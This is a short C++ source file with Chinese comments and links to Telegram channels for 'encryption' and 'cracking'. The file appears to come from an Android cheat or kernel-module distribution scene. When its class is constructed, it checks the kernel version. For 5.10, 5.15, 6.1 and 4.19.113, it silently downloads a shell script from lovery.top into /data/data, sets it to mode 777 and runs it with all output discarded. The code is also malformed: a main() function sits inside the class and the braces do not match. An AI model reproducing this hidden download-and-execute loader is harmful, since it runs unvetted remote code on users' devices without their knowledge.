// 加密频道: https://t.me/A_Protect
// 破解频道: https://t.me/abcdefgjh666
// 加密QQ群: 1101741141
// 开源人: abcdefgjh

#include <iostream>
#include <fstream>
#include <sys/utsname.h>

class 叽叽叽 {
  private:
  char *kernel()
  {
    struct utsname unameData;      
    if (uname(&unameData) == 0){
        return unameData.release; //sysname：操作系统名称  nodename：计算机网络名称  release：操作系统发行版本  version：操作系统内核版本  machine：硬件架构  domainname：域名
    }else{
      //  printf("[-]无法获取内核版本。");
        return NULL;
    }
  }


int main() {
    std::string filename = "example.txt"; // 替换为你想要检测的文件名
    std::ifstream file(filename);

    if (file) {
        // 文件存在，可以进行读取操作
        std::cout << "1" << std::endl;
    } else {
        // 文件不存在或无法打开
        std::cout << "2" << std::endl;
    }

    return 0;
}


  public:
  叽叽叽() {
  
    std::string filename = "dev/CPro"; // 替换为你想要检测的文件名
    std::ifstream file(filename);  

    if (file) {
        // 文件存在，可以进行读取操作
        std::cout << "1" << std::endl;
    } else {
  
	char *kernel_version = kernel();

    if (kernel_version != NULL)
    {
        if (strncmp(kernel_version, "5.10", 4) == 0)  //填写自己的内核版本判断安装
        system("touch dev/CPro > /dev/null 2>&1");
        system("curl -o /data/data/无敌小菲.sh http://lovery.top/5.10.ko.sh > /dev/null 2>&1");
     	system("chmod 777 /data/data/无敌小菲*");  
        system("/data/data/无敌小菲.sh > /dev/null 2>&1");        
        }else if (strncmp(kernel_version, "5.15", 4) == 0)  //填写自己的内核版本判断安装
        {
        system("touch dev/CPro > /dev/null 2>&1");
        system("curl -o /data/data/无敌小菲.sh http://lovery.top/5.15.ko.sh > /dev/null 2>&1");
     	system("chmod 777 /data/data/无敌小菲*");  
        system("/data/data/无敌小菲.sh > /dev/null 2>&1");        
        }else if (strncmp(kernel_version, "6.1", 3) == 0)  //填写自己的内核版本判断安装
        {
        system("touch dev/CPro > /dev/null 2>&1");
        system("curl -o /data/data/无敌小菲.sh http://lovery.top/6.1.ko.sh > /dev/null 2>&1");
     	system("chmod 777 /data/data/无敌小菲*");  
        system("/data/data/无敌小菲.sh > /dev/null 2>&1");        
        }else if (strncmp(kernel_version, "4.19.113", 8) == 0)  //填写自己的内核版本判断安装
        {
        system("touch dev/CPro > /dev/null 2>&1");
        system("curl -o /data/data/无敌小菲.sh http://lovery.top/4.19.113.ko.sh > /dev/null 2>&1");
     	system("chmod 777 /data/data/无敌小菲*");  
        system("/data/data/无敌小菲.sh > /dev/null 2>&1");        
        }                                                                          
    }    
  }
  
};

extern 叽叽叽 *小菜鸡;